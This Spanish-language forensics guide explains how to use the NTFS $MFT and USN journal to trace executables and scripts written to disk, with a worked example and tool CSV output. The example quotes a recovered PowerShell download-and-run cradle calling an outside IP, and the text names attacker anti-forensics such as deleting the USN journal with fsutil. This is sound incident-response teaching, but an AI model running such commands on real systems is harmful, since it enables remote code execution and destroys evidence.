---
layout: post
title: "$MFT y $UsnJrnl: ejecutables y scripts escritos en disco"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 190
lang: es
ref: windows-mft-usnjrnl-executables
tags: [windows, mft, usnjrnl, ejecucion, artefactos]
description: "Cómo reconstruir la vida de un fichero con la MFT, los cambios de nombre y el diario USN."
comments: true
last_modified_at: 2026-12-24 12:00:00 +0100
---

El carving del vídeo recuperó 1.118 entradas de creación del diario USN. La primera pregunta es cuántas puedo asociar con seguridad a una ruta. Para eso conservo la referencia y el número de secuencia.

## Dónde está

| Fichero | Ruta | Notas |
|---------|------|-------|
| `$MFT` | raíz de cada volumen NTFS | Existe siempre. El Explorador no lo muestra; lo copia una herramienta forense o un recolector de triage |
| `$UsnJrnl:$J` | `$Extend\$UsnJrnl`, flujo de datos `$J` | Existe cuando el diario está activo en el volumen. Los recolectores lo guardan como `$J` o `$UsnJrnl%3A$J` |

Los dos están bloqueados en un sistema encendido. Se obtienen de una imagen de disco o de un paquete de triage.

## Qué registra

Un registro de la `$MFT` contiene los atributos de un fichero. Dos de ellos llevan fechas:

| Atributo | Fechas | Quién las escribe |
|----------|--------|-------------------|
| `$STANDARD_INFORMATION` (`$SI`) | creación, modificación, cambio del registro, acceso | Windows y cualquier programa mediante la API normal. Las herramientas de timestomping cambian estas |
| `$FILE_NAME` (`$FN`) | las mismas cuatro | El kernel, cuando el nombre se crea, se renombra o se mueve. Un programa no puede fijarlas con la API normal |

El registro guarda además el nombre, la referencia a la carpeta padre, el tamaño y un indicador de si el registro está en uso. Al borrar un fichero se desactiva ese indicador y el registro queda como estaba hasta que NTFS lo reutiliza. Si el fichero es tan pequeño que cabe dentro del registro, su contenido está ahí (datos residentes), así que un script corto borrado todavía se puede leer.

Un registro USN contiene un cambio:

| Campo | Significado |
|-------|-------------|
| Fecha | Cuándo se escribió el cambio |
| Nombre del fichero | Solo el nombre, sin carpeta |
| Referencia del fichero y del padre | Número de registro de la `$MFT` del fichero y de su carpeta |
| Motivo (`Reason`) | Indicadores: `FILE_CREATE`, `DATA_EXTEND`, `DATA_OVERWRITE`, `DATA_TRUNCATION`, `RENAME_OLD_NAME`, `RENAME_NEW_NAME`, `FILE_DELETE`, `CLOSE`... |
| Atributos | Fichero o directorio, oculto, de sistema... |

Todas estas fechas son valores FILETIME en **UTC**.

## Cuándo se puede asociar la ruta a un proceso

Se puede afirmar:

- Que un fichero con ese nombre existió en esa carpeta, con su tamaño y sus fechas de creación y modificación.
- Con el diario: el momento en que se creó, se renombró, se modificó y se borró, en orden.
- Windows reescribe el fichero Prefetch de un programa unos diez segundos después de que arranque. Por eso un registro del diario sobre `NOMBRE.EXE-HASH.pf` es una ejecución de ese programa, y el diario lo conserva cuando la carpeta Prefetch ya ha eliminado el fichero.
- Si la creación de `$SI` es anterior a la creación de `$FN`, el fichero llegó con fechas más antiguas que su llegada: se copió o se extrajo conservando las fechas originales, o le hicieron timestomping.

No se puede afirmar:

- Que un fichero se ejecutó porque existe. Un ejecutable escrito es contexto, no ejecución.
- Quién lo escribió. Ninguna de las dos fuentes registra la cuenta ni el proceso.
- Nada anterior al diario. El diario tiene un tamaño máximo y NTFS descarta los registros más antiguos; en un volumen con mucha actividad puede cubrir solo unos días.

Qué hace un atacante: cambia las fechas de `$SI` con una herramienta de timestomping, borra los ficheros o borra el diario (`fsutil usn deletejournal`). Un registro liberado de la `$MFT` se sobrescribe en cuanto NTFS lo reutiliza para un fichero nuevo.

## Un ejemplo resuelto

Un registro de la `$MFT` y tres registros del diario, ya decodificados:

```
$MFT record 91342 (not in use)
  $FN name      upd.ps1   parent: Users\alice\AppData\Local\Temp
  $SI created   2026-11-03 09:14:07.0000000
  $SI modified  2026-11-03 09:14:07.0000000
  $FN created   2026-12-02 21:40:51.2248170
  $DATA         212 bytes, resident

$UsnJrnl:$J
  2026-12-02 21:40:51.224817  upd.ps1                     DATA_EXTEND+FILE_CREATE+CLOSE
  2026-12-02 21:41:05.530112  POWERSHELL.EXE-022A1004.pf  DATA_EXTEND+DATA_TRUNCATION+CLOSE
  2026-12-02 21:52:30.871440  upd.ps1                     FILE_DELETE+CLOSE
```

Las filas que escribe caarea:

```csv
"2026-11-03T09:14:07.000000Z","WS01","ntfs:mft:created:deleted",0,"deleted","","","C:\Users\alice\AppData\Local\Temp\upd.ps1","","","",0,"File created (record freed, file deleted): size 212; MFT #91342 seq 5; $SI created before $FN created (2026-12-02T21:40:51.224817Z): copied with old times or timestomped; zeroed sub-second times; content: IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')","C/$MFT",,,,,
"2026-12-02T21:40:51.224817Z","WS01","ntfs:usn:file_create",0,"live","","","C:\Users\alice\AppData\Local\Temp\upd.ps1","","","",0,"Executable written: upd.ps1 | USN DATA_EXTEND+FILE_CREATE+CLOSE | MFT #91342 | C:\Users\alice\AppData\Local\Temp\upd.ps1","C/$Extend/$J",,,,,
"2026-12-02T21:41:05.530112Z","WS01","ntfs:usn:prefetch_updated",0,"live","","","POWERSHELL.EXE","","","",0,"Program run (Prefetch file rewritten): POWERSHELL.EXE (POWERSHELL.EXE-022A1004.pf) | USN DATA_EXTEND+DATA_TRUNCATION+CLOSE | MFT #51877 | C:\Windows\Prefetch\POWERSHELL.EXE-022A1004.pf","C/$Extend/$J",,,,,
"2026-12-02T21:52:30.871440Z","WS01","ntfs:usn:file_delete",0,"live","","","C:\Users\alice\AppData\Local\Temp\upd.ps1","","","",0,"Executable deleted: upd.ps1 | USN FILE_DELETE+CLOSE | MFT #91342 | C:\Users\alice\AppData\Local\Temp\upd.ps1","C/$Extend/$J",,,,,
```

Cómo leerlas:

- La fila de la `$MFT` cae en el 3 de noviembre porque su hora es la creación de `$SI`, la falsificada. La nota de `commandline` da la hora de `$FN`, 2 de diciembre a las 21:40:51, que coincide con la fila del diario. Esa es la llegada real.
- `state` vale `deleted`: el registro estaba libre. El script ocupaba 212 bytes, así que su contenido seguía dentro del registro y aparece citado.
- La fila `prefetch_updated` dice que PowerShell se ejecutó catorce segundos después de escribirse el script. No dice que PowerShell ejecutara ese script. La cercanía es una pista que hay que confirmar con otras fuentes.

## Lectura del CSV de CAAREA

caarea no escribe una fila por fichero. De la `$MFT` se queda con:

- Ficheros con estas extensiones: `exe`, `dll`, `sys`, `com`, `scr`, `pif`, `cpl`, `ocx`, `bat`, `cmd`, `ps1`, `psm1`, `vbs`, `vbe`, `js`, `jse`, `wsf`, `wsh`, `hta`, `msi`, `msp`, `jar`, `py`, `pyw`, `job`.
- Solo fuera de las carpetas del sistema. Se omiten: las subcarpetas de `Windows` (salvo `Temp`, `Tasks`, `Prefetch`, `debug`, `tracing`, `Logs`, `Panther` y `System32\Tasks`), `Program Files`, `Program Files (x86)`, `ProgramData\Microsoft`, `ProgramData\Package Cache`, `$Windows.~BT`, `$Windows.~WS`, `Windows.old`, `Recovery`, `System Volume Information` y árboles de paquetes como `node_modules` o `site-packages`. Un fichero directamente en `C:\Windows` sí se conserva.
- Ficheros forenses estén donde estén: `.pf`, `.evtx`, hives del registro y sus logs, `ConsoleHost_history.txt`, `Report.wer`, `MPLog-*`.

Cada fichero da una fila en la creación de `$SI` y, si difiere en más de dos segundos, otra en la modificación de `$SI`.

| `artifact` | Significado |
|------------|-------------|
| `ntfs:mft:created`, `ntfs:mft:modified` | Registro en uso |
| `ntfs:mft:created:deleted`, `ntfs:mft:modified:deleted` | Registro liberado; `state` vale `deleted` |
| `ntfs:usn:prefetch_created`, `ntfs:usn:prefetch_updated` | Primera ejecución, ejecución posterior |
| `ntfs:usn:file_create`, `ntfs:usn:file_modified`, `ntfs:usn:renamed`, `ntfs:usn:file_delete` | Un ejecutable o script fuera de las carpetas del sistema |
| `ntfs:usn:log_cleared` | Un `.evtx` o el historial de PowerShell truncado |
| `ntfs:usn:deleted` | Un fichero Prefetch u otro fichero forense borrado |

El diario tiene nombres sin carpeta. caarea toma las carpetas de la `$MFT` del mismo volumen; sin ella la ruta es `C:\[UNKNOWN]\nombre` y se dejan fuera librerías, drivers e instaladores. Las rutas se escriben siempre con `C:\`, sea cual sea la letra que tenía el volumen.

```bash
caarea -d <carpeta> -o timeline.csv
```

El resto de fuentes y opciones está en [CAAREA en dos minutos](/es/tools/caarea-execution/).

## Referencia rápida

| | |
|---|---|
| **Ubicación** | `$MFT` en la raíz del volumen; `$Extend\$UsnJrnl:$J` |
| **Responde a** | Qué ejecutable o script se escribió, se renombró o se borró, y cuándo |
| **Fechas** | UTC. `$SI` se puede falsificar; compárala con `$FN` y con el diario |
| **No registra** | Arranques de proceso ni cuentas |
| **Retención** | Registros de la `$MFT` hasta que se reutilizan; diario hasta su tamaño máximo |
| **`artifact` en caarea** | `ntfs:mft:*`, `ntfs:usn:*` |

En la [segunda pasada de la demo](/es/tools/caarea-carving/), el primer registro recuperado de creación del diario USN lleva el offset `0x20fd03910`. Conservo el desplazamiento junto a la imagen para repetir la comprobación.

**Referencias** · [USN](https://learn.microsoft.com/en-us/windows/win32/fileio/change-journals) · [MFT](https://learn.microsoft.com/en-us/windows/win32/fileio/master-file-table)
